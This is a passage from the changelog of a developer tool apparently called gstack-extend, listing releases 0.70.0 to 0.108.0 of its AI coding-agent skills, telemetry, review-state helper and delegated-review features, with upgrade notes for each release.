- The telemetry helper and doctor look for `.extend-root` pointers in the Claude Code and Codex skill directories.
- The telemetry doctor reports whether the `preamble` start command is executable.

### Upgrade notes

- Use `setup --host cursor --uninstall` or `setup --host opencode --uninstall` to remove verified leftover skill copies.

## [0.108.0] - 2026-11-21

### Added

- All eleven skills start with the setup-installed `~/.gstack-extend/bin/preamble`, which resolves the checkout, checks for updates, and starts telemetry.
- Use `--root` to recover the checkout path or `--resume` to start a new telemetry segment after a pause.

### Upgrade notes

- After a manual update, run `./setup --host auto` from the checkout your skills use to refresh the shared start command.

## [0.107.0] - 2026-11-21

### Added

- Outside and delegated reviews recognize the documented exact no-missing-context form, and structured outside reviews recognize exact met-criterion lines.

### Upgrade notes

- Reconcile unresolved review calls before upgrading because the revised prompts change saved-call identities.

## [0.106.0] - 2026-11-20

### Added

- Callers of `/review-and-prep` can opt into documentation audit reuse and one bounded retry with `doc-audit-gap=auto` alongside `full-suite=external` and `post-audit=classify`.

### Changed

- Callers of `/review-and-prep` can add `doc-audit-gap=auto` to a review policy line that also carries `full-suite=external` and `post-audit=classify`, so a review whose documentation audit went stale reuses that audit when the later changes touch nothing any document describes (base merges that cannot interact with the change included), or runs the review's first extra audit when the change edits no product spec, instead of stopping to ask.

### Upgrade notes

- An older `/review-and-prep` install reads a policy line carrying `doc-audit-gap=auto` as none supplied and drops every key on that line, so a caller checks the installed skill for the value first and leaves it out when the check fails.

## [0.105.0] - 2026-11-20

### Changed

- A capped review whose only gap is an outside voice whose completed reply stayed unverified now keeps its first-cycle baseline, recording that voice as missing coverage, and a `repair-only` continuation reruns that voice at full scope.

### Upgrade notes

- A stopped receipt's `Full-review evidence:` row with `completed=true` can now cover a first cycle whose outside voice stayed unverified, so a consumer that read that row as proof of outside coverage should read the per-stage results in the dedicated evidence comment instead.
- Continue a stop written by this release with this release or a later one, because an older install skips the full-scope rerun of that voice.

## [0.104.0] - 2026-11-19

### Changed

- Stage runs started by hand in Codex, Grok, Cursor or Muse are now classified by the same rule as Claude, so a harness whose own session shows a terminal or host-app launch records `user-directed`, and `docs/telemetry.md` shows each harness's status and evidence.
- Stage runs started by hand in Codex or Muse now record `user-directed` when the harness's own session log shows a terminal or host-app launch, by the same rule as Claude.
- Version 4 stage-run rows can now carry the `run_mode_source` values `terminal-session` and `host-app-session`, so a consumer that validates rows against a pinned copy of `docs/stage-runs.schema.json` needs the updated schema.
- Orchestrators must send a run-mode signal for every Codex or Muse launch, including resumed sessions, or the run can be recorded as `user-directed`.

### Upgrade notes

- Stage-run rows can now carry the `run_mode_source` values `terminal-session` and `host-app-session`, and rows from harnesses other than Claude can record `user-directed`, so a consumer that validates rows against a pinned copy of `docs/stage-runs.schema.json` or assumes only Claude rows are `user-directed` needs the updated schema and logic.

## [0.103.0] - 2026-11-19

### Changed

- In this 0.x minor release `/review-and-prep` records every review's run state with `bin/review-state` by default and renders its receipts, PR text and handoffs from that state, while every published receipt and handoff line keeps its exact bytes and `run-state=record` stays accepted with no further effect.
- /review-and-prep now records run state by default when the installed helper and caller instructions are available.

### Upgrade notes

- A machine whose gstack-extend install lacks `bin/review-state` or `docs/review-run-state-calls.md` now reviews without run-state recording and writes no workflow metrics for that review, so upgrade every machine that runs `/review-and-prep` before relying on its metrics.

## [0.102.1] - 2026-11-19

### Fixed

- Reviews recorded with `run-state=record` no longer drop to the inline path when several voices or passes report the same finding, and `Unresolved:` lists that finding once.
- Review state preserves each report of a shared finding ID and lists the finding once in `Unresolved:`.

## [0.102.0] - 2026-11-18

### Changed

- Telemetry now recognizes Muse Code sessions, so their stage-run rows record `agent: "muse"` and the model Muse logged instead of recording no harness.
- Telemetry now recognizes Muse sessions and reads the named session log for model attribution.

### Upgrade notes

- Stage-run rows can now carry the agent value `muse`, so a consumer that validates rows against an older copy of `docs/stage-runs.schema.json` needs the updated schema.
- Consumers with a pinned v4 telemetry schema need to refresh it to accept the new `muse` agent value.

## [0.101.1] - 2026-11-18

### Changed

- `bin/review-state build` now treats `null` on a flag that takes an ID, commit, timestamp, enum value, URL, session ID, part label or count as an omitted flag, and fills in a voice's only completed attempt when a `voice-complete` call names neither an attempt nor a `--not-applicable` reason.
- Review-state treats literal `null` as omission on eligible nullable flags and reports the sole completed attempt it selects when both selection flags are absent.
- Literal `null` on eligible flags now omits the flag without an override warning.

### Upgrade notes

- A literal `null` on a flag that `build` used to drop with an override warning, such as `--delta-from` on a full pass, is now dropped silently and adds no `build-overrides.jsonl` entry.

## [0.101.0] - 2026-11-18

### Changed

- The experimental review-state helper now reclaims a lock left behind by a crashed writer on the same machine, refuses a run state recorded on another host, moves a corrupt run state aside when a new run starts in its directory, and reports Git execution failures and unexpected errors as a separate internal-error result with exit code 5.
- `review-state` automatically reclaims eligible stale locks and refuses valid state bound to a different hostname.
- `review-state start` can preserve eligible corrupt state in a named backup before starting a new run.
- `review-state` reports execution failures as `internal-error` with exit code 5 and includes a trace when the evidence directory can accept it.

### Upgrade notes

- Review-state helpers from earlier releases read a run state written by this release as a newer schema and fall back to the inline review path, so a machine with an older install must be upgraded before it resumes such a run.

## [0.100.0] - 2026-11-18

### Changed

- `bin/review-state` gains a `full-review-record` command, with its own `--help`, that writes and checks the cycle-1 full-review records `/review-and-prep` keeps in its evidence directory, and the skill now calls it in one line instead of carrying those checks as an inline program.
- The new `bin/review-state full-review-record` command writes and checks cycle-1 full-review evidence.

## [0.99.0] - 2026-11-17

### Changed

- `/review-and-prep` and `/ship-and-land` now name their evidence files in pull request bodies and receipt comments by a path relative to their evidence roots, so published pull request text no longer shows where local state is kept.
- Pull request receipts from `/review-and-prep` and `/ship-and-land` now use locators relative to the producing skill’s evidence root.
- `scan-text` recognizes the current run’s directory name in evidence locators.

### Upgrade notes

- A tool that opened the `Full receipt:`, `record:`, `section:` or `Evidence:` paths from pull request text as local files, including the `Full receipt:` line in the `## Ship and land` section, must now resolve them under the matching evidence root, as the receipt locators section of `docs/workflow-handoffs.md` describes; receipts written before this release keep their old paths and still read as before.

## [0.98.2] - 2026-11-17

### Changed

- `/review-and-prep` now states each of its rules once, so the skill is shorter, its stopped and paused receipts follow the same table of conditional lines as the final receipt, and the Greptile question for a run that is still incomplete no longer says it is asked only once.
- `/review-and-prep` uses one conditional-line table for final, paused and stopped receipts.
- The Greptile wait question now explains that it repeats only after the wait you choose.
- `/review-and-prep` treats helpers and referenced docs as unavailable when its preamble prints no `EXTEND_ROOT:`.

### Upgrade notes

- A caller that reads a stopped or paused full receipt may now find conditional lines there, such as the `repair-review:` lines, that only the final receipt listed before, in the same grammar.

## [0.98.1] - 2026-11-17

### Added

- Coverage audits can now record skipped coverage without a threshold and retain long threshold explanations in the result with override warnings.
- `build record` now accepts `--dir DIR` between `record` and its subtype.

### Changed

- The review run-state builder now records a skipped or not-applicable coverage audit whose reason is in the result, writes threshold `n/a` when no coverage percentage is given, moves an over-long threshold explanation into the result with an override warning instead of refusing, and accepts the state directory option between `record` and its subtype.

### Upgrade notes

- Coverage audits that used to be refused for an over-long threshold explanation now record successfully, with the explanation in the result and an override warning.
- Tools that read a recorded coverage threshold now see `n/a` when no coverage percentage is given.

## [0.98.0] - 2026-11-17

### Added

- A delegated diff-mode prompt that stays within 180 KiB now also carries the full text of the changed non-test source files, so the part can see definitions and callers outside the diff hunks.
- Diff-mode reviews can attach complete changed source files when the prompt remains within 180 KiB.

### Changed

- Delegated review parts now receive their checklist and output schema before the diff, so a provider that cuts off a long prompt loses diff text rather than the part's instructions, and a part whose material arrives cut off returns to the host model.
- Review receipts now list one `Delegated part:` line per delegated part for each review cycle that ran it, in cycle order, so a reader can count each part's calls and findings across the whole review.
- Delegated review rules and checklists now precede diff material.
- Review receipts retain delegated call and finding lines for every review cycle.

### Upgrade notes

- Configured delegate providers now also receive the full text of changed non-test source files when the prompt fits within 180 KiB, which shows them more of the repository and raises their input usage.
- Every delegated prompt changed, so a review resumed across the upgrade sends its delegated parts again instead of replaying their saved results.
- A receipt reader that keeps one `Delegated part:` line per part still reads the latest cycle; to count every cycle it must sum `findings=` over the distinct `call=` values.

## [0.97.3] - 2026-11-17

### Changed

- The run-state request builder now names the earlier correction that a new correction on the same review finding replaces, so callers can omit `--supersedes`, and a `--supersedes` that names the wrong correction is replaced with a warning instead of being refused.
- `bin/review-state build record correction` derives `--supersedes` from run state and warns when replacing a conflicting value.

### Upgrade notes

- A correction request the helper used to refuse for a wrong `--supersedes` now records with the helper's value, so check the builder's override warnings and its overrides log when a correction chain looks wrong.

## [0.97.2] - 2026-11-17

### Changed

- Under the opt-in `blocking=shown` review policy value, `/review-and-prep` now runs one bounded reproduction probe before it leaves a concrete `CRITICAL` finding from an adversarial pass, a red team or an outside voice non-blocking, and a finding that probe reproduces now blocks readiness.
- `/review-and-prep` runs one bounded reproduction probe for qualifying critical findings under `blocking=shown` before leaving them unshown.

### Upgrade notes

- Callers that send `blocking=shown` may see more reviews held for a fix, and each such finding can add up to five minutes of probe time to a review.

## [0.97.1] - 2026-11-17

### Changed

- The run-state request builder now records a correction that rejects a review finding with resolution `unknown`, and when a flag contradicts a value the helper sets from another flag it uses the helper's value, prints a warning and records the override in its result and in the evidence directory instead of refusing.
- `review-state build` derives determined values, warns about overridden flags, and preserves successful legacy correction replays.

### Upgrade notes

- Requests the helper used to refuse for such a contradicting flag now record with the helper's value instead, so check the builder's override warnings and its overrides log when a recorded value looks wrong.

## [0.97.0] - 2026-11-16

### Added

- `bin/review-delegate run` accepts optional `--settled FILE` context.

### Changed

- `/review-and-prep` now gives every review part the approved plan's accepted decisions and an optional `.gstack/review-rules.md` read from the base branch, and records a finding that only contests one of them on its own `Finding settled:` receipt line.
- `/review-and-prep` gives review parts approved decisions and base-branch rules, with a separate settled-finding disposition and safety precedence.

### Upgrade notes

- Delegated and outside review calls now also receive that settled text, so a configured provider sees the plan's decisions, and a review resumed across the upgrade makes new delegate calls because their prompts changed.

## [0.96.0] - 2026-11-16

### Added

- `bin/review-state build` creates canonical run-state requests from fact flags and evidence files.

### Changed

- With `run-state=record`, `/review-and-prep` now sends every run-state record through the review-state helper's new `build` subcommand, which turns the facts the review knows into the request, so a hand-written payload mistake no longer costs the run its recorded state.
- `run-state=record` now directs all state-writing calls through the builder.

## [0.95.0] - 2026-11-16

### Changed

- In `/review-and-prep`, a second review cycle that runs at full scope now records its review of the first cycle's fixes, so a capped review whose first cycle reproduced a defect can still continue under `continuation=repair-only`, and a policy that pairs `in-cap=full` with `continuation=repair-only` prints a warning when it is read.
- Under the opt-in `post-audit=classify` review policy value, a change after the last documentation audit that touches only test runners, pregate maps, test-selection maps, test helpers, tests or fixtures, and that names no document, is classified `test-tooling` and continues without an owner stop, while package manifests, CI workflows and install entry points still stop for the owner.
- A completed full-scope second review cycle can now satisfy the review cap after rerunning each previously reproduced probe.
- Under `post-audit=classify`, eligible `test-tooling` changes can proceed after the final documentation audit while preserving test gates.

### Upgrade notes

- Tools that read `Post-audit change:` receipt lines can now see `class=test-tooling`.
- A capped review whose second cycle ran at full scope can now report full-review evidence where it used to report it unavailable, so a relayed `continuation=repair-only` prompt can continue instead of waiting for a full continuation.

## [0.94.5] - 2026-11-15

### Changed

- Opted-in `run-state=record` reviews now record a delegated part whose wall time or token counts were not reported, storing them as unknown and printing `unknown` in its `Delegated part:` line, instead of falling back to `Run state: unavailable`.
- `/review-and-prep` now creates its evidence directory before review starts, keeps delegate call claims in one directory per branch so a continuation reuses them, and keeps the pregate record and documentation section inside the invocation's evidence directory.
- `review-state` accepts unknown delegate measurements as `null` and renders them as `unknown`.
- `/review-and-prep` creates its evidence directory before review and keeps delegate claims in a persistent branch directory.

### Upgrade notes

- A continuation of a branch whose earlier invocation kept delegate calls inside its own evidence directory does not reuse those saved calls, so a delegated part may run, and be paid for, once more.
- An older run-state helper that reads a run state holding an unknown delegate count reports `newer-schema`, and that review continues without recorded state.

## [0.94.4] - 2026-11-15

### Changed

- Opted-in `/review-and-prep` runs that send `run-state=record` keep recording when a delegated part's attempt carries the delegate runner's own result entry or a review candidate names its Git tree, and every `/implement` handoff leads its `Coverage:` line with the deferred and blocked counts, zeros included.
- Opted-in review recording accepts matching `candidate.tree` values and complete delegate runner rows while preserving metrics export compatibility for named review voices.
- The `/implement` instructions require numeric deferred and blocked counts and check the final prompt when a checklist is separate.

## [0.94.3] - 2026-11-15

### Changed

- By-hand skill runs in a supported harness that exposes a trustworthy launch signal now record that harness and count as hand use in local telemetry reports instead of reading as unattributed.
- Grok sessions with a valid `GROK_SESSION_ID` now support harness detection and session pairing without `GROK_AGENT=1`.

### Upgrade notes

- Local telemetry counts by harness and run mode will shift after upgrading because runs that previously read as unattributed are now attributed, while existing ledger rows are not rewritten.

## [0.94.2] - 2026-11-15

### Changed

- Acceptance records distinguish verified review runs from missing evidence and document hand-use qualification by launch type.

## [0.94.1] - 2026-11-14

### Changed

- `bin/review-state record pass` now supplies omitted pass timestamps and preserves them on replay.
- Attempt findings accept upstream `CRITICAL` and `INFORMATIONAL` severity labels.
- Opted-in run-state refusals include bounded, escaped details from the first validation violation.

### Fixed

- Opted-in `/review-and-prep` runs that send `run-state=record` now keep recording when a pass leaves out its start or completion time or a finding carries upstream's critical or informational severity label, and a refused record's `Run state:` receipt line names the field the helper rejected.

## [0.94.0] - 2026-11-14

### Added

- Each review-state command's help now shows an example request.
- Command help includes request, render, show and export examples.

### Changed

- The experimental review-state helper now removes temporary files left by interrupted writes, syncs its directory after each write, and refuses a write whose evidence file changed while it waited for its lock.
- `bin/review-state` rechecks evidence under its write lock and refuses changed evidence.
- `bin/review-state` reserves `review-run-state.json.tmp-<pid>-<hex>` names and rejects matching input files and new evidence paths or targets.
- Recorded writes clean stale temporary files, sync the state directory and aggregate nonfatal issues in `detail.warnings`.

### Upgrade notes

- Under the experimental `run-state=record` review policy value, a review-state write whose evidence file changes while the helper waits for its lock is now refused with rule `evidence-changed`, so that review stops recording its run state and writes its receipts as before.

## [0.93.2] - 2026-11-14

### Fixed

- Opted-in reviews that delegate parts now keep their run state, because `bin/review-state start` accepts the `delegate=` part names in `policy.delegation` and stores them as its part labels.
- Delegated reviews can record run state using the six policy part names.
- Malformed continuation objects receive specific shape advice.

### Upgrade notes

- A review that fell back to inline output before this update stays inline when it resumes, so only reviews started after updating record their run state.

## [0.93.1] - 2026-11-13

### Fixed

- `bin/secret-dispositions` again evaluates a failing secrets check from current installed gstack, whose added-line parts carry `texts`, so a reviewed false positive can satisfy the gate instead of the evaluator stopping with unavailable evidence, while a finding in a file git treats as binary is refused by name.
- `bin/secret-dispositions` accepts both `text` and `texts` parts and explicitly refuses findings in binary parts.

## [0.93.0] - 2026-11-13

### Added

- The experimental review-state helper gains a read-only `show` command that summarizes a recorded run for resuming it.
- `review-state show` inspects recorded review state without modifying it.

### Changed

- Under the experimental `run-state=record` review policy value, `/review-and-prep` resumes a paused or interrupted review from its recorded run state instead of rebuilding its records, and continues without the state when the state is missing or does not match the run.
- Interrupted review sessions can resume from their recorded checkpoint.
- Older helper copies reject states containing an `interrupted` segment.

### Upgrade notes

- A recorded review run that was resumed after an interruption is reported as `newer-schema` by an older review-state helper, which then stops recording that run and leaves its receipts to be written by hand.

## [0.92.0] - 2026-11-13

### Changed

- Under the experimental `run-state=record` review policy value, `/review-and-prep` renders its receipt comments, PR body section, handoff prompts and stage lines from the recorded run state with the review-state helper, with the same bytes as before, and writes any output the helper refuses the way it did before.
- With `run-state=record`, `/review-and-prep` renders receipts, PR text and handoffs from run state, with inline fallback when rendering is unavailable.
- `Checks not run:` omits baseline `probe-<id>` gates.

## [0.91.0] - 2026-11-13

### Changed

- `/review-and-prep` no longer asks about the digits in its own evidence-directory path or the comment number in its own PR comment links when it scans PR text for credentials and PII, and the same numbers anywhere else are still flagged.
- `secret-dispositions scan-text` recognizes verified run evidence paths and PR comment links during review text scans while preserving other findings.

## [0.90.0] - 2026-11-12

### Added

- The experimental `bin/review-state` helper gains a read-only `render` command and a `ready` checkpoint kind for building review receipts, PR body sections and handoff lines from a recorded run, and no workflow calls them yet.
- `review-state render` renders experimental review receipts and handoffs from recorded state.
- `review-state checkpoint` accepts `ready` checkpoints before a run is marked prepared.

### Upgrade notes

- A recorded review run that contains the new `ready` checkpoint is reported as `newer-schema` by an older `bin/review-state`, which then stops recording that run and leaves its receipts to be written by hand.

## [0.89.2] - 2026-11-12

### Fixed

- The docs-ship test for SHA claims now uses a fixed fixture, so that check stays the same from run to run.

## [0.89.1] - 2026-11-12

### Changed

- Review prompts place `VERDICT:` after `Recommendation:`, and delegate parsing accepts that final line.

### Fixed

- Outside-voice and delegated reviews now ask the reviewer to end with the verdict line that installed gstack 1.99.0.0 and later requires, after the recommendation, so a complete review with only advisory findings or none is no longer recorded as missing coverage because of its line order.

### Upgrade notes

- A review paused before this upgrade and resumed after it sends new outside-voice and delegate calls instead of replaying the saved ones, because the changed review prompt gives each call a new identity.
- Reviews resumed across this update may make fresh outside and delegated calls because the prompt identity changes.

## [0.89.0] - 2026-11-12

### Added

- `/review-and-prep` accepts a new opt-in review policy value, `run-state=record`, that records each review's run state through the experimental review-state helper and derives the review's workflow metrics, finding attribution and any missing stage-run rows from that state.
- `/review-and-prep` accepts opt-in `run-state=record` for experimental recording and derived metrics.

### Upgrade notes

- A caller whose own review-policy parser predates `run-state=record` reads a returned policy carrying it as malformed and holds, so update that parser before passing the value.
- Update caller review-policy parsers before passing `run-state=record`; older parsers hold the returned policy as malformed.

## [0.88.0] - 2026-11-11

### Added

- The telemetry helper gains an experimental `derive` command that writes a review's workflow metrics, finding attribution and any missing stage-run rows from the run state the experimental review-state helper records, and that helper gains a read-only `export` command; no installed skill calls either yet.
- `bin/review-state export --dir DIR` projects recorded review state without changing it.
- `bin/gstack-extend-telemetry derive --dir DIR` recovers telemetry from recorded review state and requires Bun 1.3.3 or newer.

### Upgrade notes

- `bin/gstack-extend-telemetry derive --dir DIR` requires Bun 1.3.3 or newer.

## [0.87.0] - 2026-11-11

### Added

- Telemetry start now prints an explicit `GE_TELEMETRY: unavailable` line with its reason when it cannot write its state directory, and the experimental review-state helper now reports its version, refuses a state written under a newer schema with its own reason, and adds retry hints and segment numbers to its results and records.
- Telemetry start reports state and handoff storage failures.
- Review-state adds version identity, compatibility checks, retry hints, and record segments.

### Upgrade notes

- Anything that treated telemetry start output as empty when its state directory is unwritable now receives one `GE_TELEMETRY: unavailable` line, which never matches the documented session-line pattern.

## [0.86.2] - 2026-11-10

### Fixed

- Delegated reviews accept punctuation after `because` in a closing recommendation, avoiding an unnecessary fallback when the findings are valid.
- Delegated reviews accept punctuation after `because` in closing recommendations, preserving valid findings that previously fell back.

## [0.86.1] - 2026-11-10

### Changed

- Interactive `/docs-ship` runs continue to the merge question and merge only after an explicit answer.
- Interactive `/docs-ship` runs that pass continue to the merge question in the same invocation.

## [0.86.0] - 2026-11-10

### Added

- Adds bin/review-state, an experimental helper that records one review run's state in its evidence directory; no skill calls it yet, so every review output is unchanged, and its stored state format may change before a skill calls it.
- Adds experimental `bin/review-state` to record review state without changing existing review output.

## [0.85.0] - 2026-11-10

### Added

- A compatibility catalog documents stable interfaces, experimental exclusions, version rules and recovery guidance.

### Changed

- The quota ledger no longer reads Conductor's Cursor SDK store and drops its `--conductor-store` option and the `conductor` value of `--route`, and a new compatibility catalog lists the stable interfaces, experimental exclusions, support conditions and recovery links.

### Removed

- Quota stops reading Conductor's Cursor SDK store and rejects `--conductor-store` and `--route conductor`; remove those arguments from existing commands.

### Upgrade notes

- Quota commands that pass `--conductor-store` or give `conductor` as the `--route` value now fail with a usage error (exit 2), so remove those arguments; runs recorded earlier with that route still appear unchanged in unfiltered runs output and in summaries grouped by route.

## [0.84.0] - 2026-11-10

### Changed

- `/implement`, `/review-and-prep` and `/ship-and-land` now treat a checkout as host-managed when the agent's environment sets a non-empty `GSTACK_EXTEND_WORKSPACE_OWNER`, and they still recognize Paseo worktrees as the one documented provider.
- Workflow guards honor a nonempty `GSTACK_EXTEND_WORKSPACE_OWNER` and retain Paseo as a documented provider.
- `/full-review` and `/pair-review` replace their Conductor visibility rule with a host-neutral rule and still ask every user-facing question through the question tool.
- `/full-review` and `/pair-review` use host-neutral visibility rules while retaining prompt and receipt ordering.

### Removed

- Conductor workspaces are no longer recognized, and `/implement` and `/ship-and-land` no longer keep handoff or temporary files in Conductor's `.context/` directory.
- Conductor-specific detection and `.context/` storage fallbacks are removed.

### Upgrade notes

- A host or orchestrator other than Paseo must set `GSTACK_EXTEND_WORKSPACE_OWNER` in every agent it starts in a checkout it owns, or `/ship-and-land` will no longer decline land's branch and worktree cleanup offers there.
- Setting `GSTACK_EXTEND_WORKSPACE_OWNER` on a session you run by hand also makes telemetry record that run's mode as unknown rather than user-directed, as `docs/telemetry.md` documents.

## [0.83.0] - 2026-11-10

### Added

- `/review-and-prep` accepts an optional `blocking=shown` value on its `Review policy:` line: a finding outside the safety classes blocks readiness only when a failing command, test or reproduction, or a documentation line the pull request made wrong, shows it at the reviewed head.
- `/review-and-prep` accepts an optional `post-audit=classify` value: a change made after the documentation audit's last attempt stops for the owner only when it touches documented behavior, and the receipt names each such change and why.
- Callers check installed support before sending either new policy value.

### Changed

- The handoff contract documents capped-review recovery while preserving stopped-draft restrictions. A review stopped at its cycle cap reaches shipping through its repair-only continuation, and `/ship-and-land` still refuses a stopped draft.

### Upgrade notes

- Before sending either value, check the loaded skill with `grep -F` for that value in the installed `SKILL.md`; an older install reads the policy line as `none supplied`.

## [0.82.0] - 2026-11-09

### Added

- `/plan-track` plans can carry release-note and upgrade-risk lines, and `/review-and-prep` can print user-facing-change lines after its ship handoff, under a grammar documented in `docs/workflow-handoffs.md`.
- Plans and prepared review handoffs can carry release disclosures, and delegated reviews use percentage confidence scores.

## [0.81.0] - 2026-11-09

### Added

- `bin/review-delegate` accepts an opt-in tools-mode provider (`"access": "tools"` with `"cli": "claude-code"` and `"commands"`) that runs Claude Code with its normal HOME and sign-in in a disposable copy of the repository at the reviewed head, limited by Claude Code's own permission flags; diff-only providers and runs without a `Review delegates:` line are unchanged.

### Upgrade notes

- An older runner refuses a configuration carrying `access`, `cli` or `commands` as `config-malformed`, so delegation turns inactive and every part runs on the host model; a caller first checks that `review-delegate --help` contains `"access": "tools"`.

## [0.80.0] - 2026-11-09

### Changed

- `/review-and-prep` writes a short PR body (about 3,000 characters or less) and one compact receipt comment; the full receipt moves to a file in the review's local evidence directory, linked by path and SHA-256; `/ship-and-land`'s `## Ship and land` section becomes a short summary linking its own full receipt file, and the 0.79.0 45,000-character budget and its dedicated evidence comment are retired.

### Upgrade notes

- On a machine without the preparing run's evidence directory, `/ship-and-land` cannot read the full receipt, so release-only and receipt-based review reuse fall back to the FULL path (no wrong pass, more work); a PR prepared by an older install keeps working: a receipt comment without a `Full receipt:` line is read as a legacy full receipt, and markers, the `review-and-prep/v1` token and all handoff prompts are unchanged.

## [0.79.0] - 2026-11-09

### Changed

- `/review-and-prep` keeps every PR body it writes at or under 45,000 characters by moving the completion matrix, and then other bulky evidence, into one linked PR comment; a missed full-review record is now reported at the next cycle's start instead of only at the cycle cap.

### Upgrade notes

- A review run that straddles the install update reads a record written by the older prose (free-form keys) as unreadable, which the stop already treats as no record (`record-missing`); nothing a consumer parses changes.

## [0.78.0] - 2026-11-09

### Changed

- `/pair-review` lists only checks that need your judgment or access, prepares each one and attaches what the agent observed, and verifies a fix itself before asking you to retest; it no longer offers coverage bundles, coverage-graph review or coverage editing.

### Upgrade notes

- A session started by an earlier version keeps its recorded results; its `Covers:` links are ignored, so they no longer bundle items or pull them back when a covering item fails.

## [0.77.0] - 2026-11-08

### Changed

- stage-runs rows are now schema_version 4 with 29 fields.
- Host attribution comes from the orchestration contract's `GSTACK_EXTEND_WORKSPACE_OWNER` signal; telemetry no longer reads `PASEO_AGENT_ID` or `CONDUCTOR_SESSION_ID`.
- A Claude session with no orchestration or workspace-owner signal counts as hand use (`user-directed`) when its entrypoint is Paseo's (`run_mode_source` `paseo-entrypoint`), as well as `cli`.
- The Conductor Cursor-store reader and the `conductor` usage route are removed.
- `gstack-extend-telemetry report` gains `--by-host` and a repeatable `--state-dir DIR` (an absolute path), so it can read state directories synced from other machines.

### Upgrade notes

- A reader or schema copy pinned to v3 reports new rows as unsupported until it upgrades. Old rows, including `conductor` and `paseo` values, stay valid.
- Hosts must set `GSTACK_EXTEND_WORKSPACE_OWNER`, and orchestrators `GSTACK_EXTEND_RUN_MODE=orchestrated` on every stage, to be attributed. Without the run-mode signal, an interactive `cli` or Paseo-entrypoint launch outside a host-managed workspace still counts as hand use.
- Rollback: reinstall the previous release. Its reader reports v4 rows as unsupported and keeps them; never rewrite rows. Recovery guidance: `docs/installation.md#version-numbers` and docs/telemetry.md "Reader-first migration and rollback".

## [0.76.1] - 2026-11-08

### Fixed

- `upstream-check`'s probe writes its output stream in chunks through `fs.writeSync`, retrying briefly on `EAGAIN`, so its output is complete before the probe continues or exits.
- `setup` writes its self-registration log under `${TMPDIR:-/tmp}` instead of `/tmp`.

## [0.76.0] - 2026-11-08

### Changed

- `/docs-ship` selects its doc-pinning tests from the base branch's pregate policy (`gstack-pregate --stage tests --explain`, which selects and runs nothing) when the repository has one, and reports the selection source; a repository with no base policy or no installed pregate keeps today's text-scan selection and says so.

### Upgrade notes

- In a repository with a base pregate policy, docs PRs may run different tests than the old text scan picked; tests only the old scan would have chosen are listed but not run; under a strict policy, `.rst`, `.adoc` and `.txt` docs the policy does not map become findings until it maps them; an invalid policy, a pregate refusal or unbindable pregate output stops `/docs-ship` with `CHANGES`.

## [0.75.1] - 2026-11-08

### Added

- Fresh checkouts can run the full suite with one command, `scripts/full-suite.sh`, which cds to the repository root even when `CDPATH` is exported.

## [0.75.0] - 2026-11-08

### Changed

- `/review-and-prep` now accepts two opt-in review-policy additions: `red-team=ensure` runs a red team when the installed `/review` has none, and `delegate=` now also takes `adversarial` (the native adversarial pass) and `red-team`, each sent to the provider and model its `review-delegates/v1` file maps; a run with no `Review policy:` line is unchanged.

### Upgrade notes

- An older `/review-and-prep` install reads a policy line carrying either addition as `none supplied`, and an older H-E parser holds it as `policy-malformed`, so callers first check `grep -F 'red-team=ensure'` and `grep -F 'delegate=adversarial,red-team'` against the installed skill; `bin/review-delegate` gains `--adversarial` and `--caught` and the refusal `caught-unreadable`, while its existing flags, exits and output keys are unchanged.

## [0.74.0] - 2026-11-08

### Changed

- `/pair-review`, `/ship-and-land`, `/full-review`, `/roadmap` and `/project-spec` now end their final message with a `Stage handoff: stage-handoff/v1` line; existing handoff prompts are unchanged.

## [0.73.0] - 2026-11-07

### Changed

- `/review-and-prep` now checks agent-checkable items (flows, interactions, rendered pages, command and API output) itself, through an installed upstream QA skill, before any manual-testing pause, and pauses for `/pair-review` only for checks that need the user's judgment or access (look and feel, a device the agent cannot drive, credentials only the user holds, a decision, a destructive action against a shared environment).

### Upgrade notes

- Upgrade with `bin/update-run`. A PR that used to pause for flow testing may now go on to Greptile and readiness with no H-C hold; the H-C marker, PAUSED receipt and `Run /pair-review for draft PR` prompt are unchanged; an item no installed QA skill can drive still pauses, with the reason on its matrix row; preparation can take longer while a QA skill runs; `/ship-and-land` on an unprepared PR now hands off to `/review-and-prep` whenever an agent-checkable item is pending.

## [0.72.2] - 2026-11-07

### Fixed

- An explicit plain project root is now accepted when an ancestor directory contains an empty `.git` folder.

### Upgrade notes

- Upgrade with `bin/update-run`. This release fixes how explicit plain project roots are detected; no skill, command or file format changes.

## [0.72.1] - 2026-11-07

### Changed

- The project spec now defines 1.0 as the maintainer's own real use, by hand and through an orchestrator; a public release is the planned next stage.
- No workspace host or orchestrator is required: the spec commits to a published orchestration contract (what a host or orchestrator must provide, and what each stage promises), with support claimed only for the combinations actually exercised.
- Bounded, measured stage effort is now a 1.0 outcome, including recording by-hand runs correctly in telemetry.
- The roadmap is regenerated against the revised spec; README's product direction and CLAUDE.md's workspace-host rule follow it.

### Fixed

- The 0.72.0 release notes now state that retiring `/autoplan-lean` is a breaking change and how to migrate.

### Upgrade notes

- Upgrade with `bin/update-run`. This release changes documentation only; no skill, command or file format changes.

## [0.72.0] - 2026-11-07

### Removed (breaking)

- The `/autoplan-lean` skill is retired, along with its `bin/autoplan-lean` launcher and its `src/autoplan-lean/` module. Use `/plan-track` to plan a small, well-specified card in one session, or upstream gstack's `/autoplan` for the full multi-voice review.
- `bin/upstream-check` no longer runs the `/autoplan-lean` skip-list and criteria checks. Its other checks, their order, exit codes and the `upstream-check/v1` line grammar are unchanged.
- `stage-handoff/v1` no longer lists `/autoplan-lean` as a producer. Its grammar and values are unchanged.

### Upgrade notes

- Upgrade with `bin/update-run`. `setup` now treats `autoplan-lean` as a retired skill and removes the installed copy from each host it installed it to, under the existing install-safety rules. A user-owned or regular file at that path is left in place and reported.
- This removes a skill name, which is a stable surface, so it ships as a 0.x MINOR release. Anything that invokes `/autoplan-lean` or `bin/autoplan-lean` by name must move to `/plan-track` or `/autoplan`. Other skills and commands keep working unchanged.
- Shared code that other commands import (outside-review, upstream-check, secret-dispositions and the telemetry helpers) is kept. Historical telemetry rows naming `autoplan-lean` stay readable.

## [0.71.0] - 2026-11-07

### Added

- Telemetry records run modes and per-host usability.

### Fixed

- Symlinked usage sinks are preserved.
- Telemetry reports complete the privacy contract and record coverage gaps.

### Upgrade notes

- Upgrade with `bin/update-run`.
- Existing setups keep working. Telemetry now records run modes and per-host usability; reports follow the privacy contract.

## [0.70.0] - 2026-11-06

### Added

- Roadmap packing follows collision-contract/v1. Shared docs packing uses a CLAUDE.md marker and the contract's scan-scope and CLAUDE.md limits.

### Fixed

- roadmap-pack reads the audit's CLAUDE.md and bounds collision matching.

### Upgrade notes

- Upgrade with `bin/update-run`.
